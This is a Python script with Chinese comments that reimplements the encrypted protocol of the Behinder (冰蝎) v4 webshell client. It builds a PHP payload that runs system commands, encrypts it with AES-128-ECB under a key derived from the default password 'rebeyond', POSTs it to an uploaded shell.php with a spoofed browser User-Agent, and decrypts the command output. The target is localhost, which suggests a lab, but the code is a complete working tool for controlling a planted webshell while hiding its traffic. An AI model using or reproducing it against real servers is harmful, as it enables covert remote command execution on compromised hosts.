#!/usr/bin/env python3
"""冰蝎 v4 协议客户端（stdlib 复现，零第三方依赖）

整体原理：
  冰蝎客户端和服务端之间不传明文，而是把要执行的 PHP 代码整体加密：
    1) 客户端构造一段 PHP payload（含 main() 调用 + encrypt() 函数定义）
    2) 用 AES-128-ECB(key) 加密 payload，再 base64，作为 HTTP POST body
    3) 服务端 shell.php 解密 body 并 eval，payload 执行系统命令
    4) payload 把结果用 encrypt() 加密后 echo 回来
    5) 客户端解密响应 base64 得到明文结果
  密钥 key = MD5(连接密码) 前 16 位，默认密码 rebeyond -> e45e329feb5d925b

加密用 openssl 命令行（macOS/Linux 自带），避免依赖 pycryptodome。
"""
import base64
import hashlib
import subprocess
import sys
import urllib.request

PASSWORD = "rebeyond"
KEY = hashlib.md5(PASSWORD.encode()).hexdigest()[:16]
SHELL_URL = "http://127.0.0.1:8921/uploads/shell.php"


# 单个函数：调 openssl 做 AES-128-ECB 加/解密，输入输出都是 base64 字符串
def aes_ecb_b64(data_bytes, key, decrypt=False):
    op = "-d" if decrypt else "-e"
    key_hex = key.encode().hex()
    proc = subprocess.run(
        ["openssl", "enc", "-aes-128-ecb", op, "-K", key_hex, "-nosalt"],
        input=data_bytes, capture_output=True, check=True,
    )
    return base64.b64encode(proc.stdout).decode() if not decrypt else proc.stdout


# 构造冰蝎风格的 PHP payload：执行命令 -> 用 encrypt() 加密回显
def build_payload(cmd):
    php = r'''@error_reporting(0);
function encrypt($data){
    $key="%s";
    return base64_encode(openssl_encrypt($data, "AES-128-ECB", $key, OPENSSL_PKCS1_PADDING));
}
ob_start(); system("%s"); $r = ob_get_contents(); ob_end_clean();
$result = array("status"=>base64_encode("success"), "msg"=>base64_encode($r));
echo encrypt(json_encode($result));
'''
    return php % (KEY, cmd.replace("\\", "\\\\").replace('"', '\\"'))


def execute(cmd, url=SHELL_URL, verbose=False):
    payload = build_payload(cmd).encode()
    # 冰蝎的请求体 = base64(AES(payload))
    body = aes_ecb_b64(payload, KEY)
    req = urllib.request.Request(
        url, data=body.encode(),
        headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                               "AppleWebKit/537.36 Chrome/99.0.4844.74 Safari/537.36"},
        method="POST",
    )
    resp = urllib.request.urlopen(req, timeout=10).read()
    # 响应 = base64(AES(json))，解密后 base64_decode(msg) 得命令输出
    plain = aes_ecb_b64(base64.b64decode(resp), KEY, decrypt=True).decode("utf-8", "replace")
    import json
    obj = json.loads(plain)
    out = base64.b64decode(obj["msg"]).decode("utf-8", "replace")
    if verbose:
        print("[*] 请求体长度:", len(body), " 响应体长度:", len(resp))
    return out


if __name__ == "__main__":
    cmd = " ".join(sys.argv[1:]) or "id"
    print("[*] 目标:", SHELL_URL)
    print("[*] 密钥:", KEY)
    print("[*] 执行命令:", cmd)
    print("=" * 50)
    print(execute(cmd, verbose=True))
